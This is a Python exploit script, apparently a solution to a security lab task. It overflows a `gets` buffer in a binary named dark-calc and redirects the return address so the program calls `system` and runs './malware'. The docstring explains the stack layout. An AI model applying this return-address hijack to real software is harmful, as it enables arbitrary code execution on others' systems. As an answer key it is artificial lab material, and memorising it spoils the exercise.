#!/usr/bin/env python3
"""Task 1: overflow `input` and hijack its return address to run ./malware.

Stack frame of `input` in attack/dark-calc:

    [rbp - 0x10 .. rbp - 0x01]  char expression[16]    (MAXLEN + 1)
    [rbp + 0x00 .. rbp + 0x07]  saved rbp
    [rbp + 0x08 .. rbp + 0x0f]  saved return address

`gets(expression)` performs no bounds checking, so 24 bytes of padding reach the
saved return address.  We redirect it to `eval`'s `mov edi, 0x6030d0;
call system` sequence (0x401a6b), which skips the wrapper construction and runs
`system(command_buf)`.  Because `strcpy(command_buf, expression)` already copied
our leading string into the global `command_buf`, that command is "./malware".
"""
import struct
import sys

payload = b"./malware\x00" + b"A" * 6 + b"B" * 8 + struct.pack("<Q", 0x401A6B)

sys.stdout.buffer.write(payload)
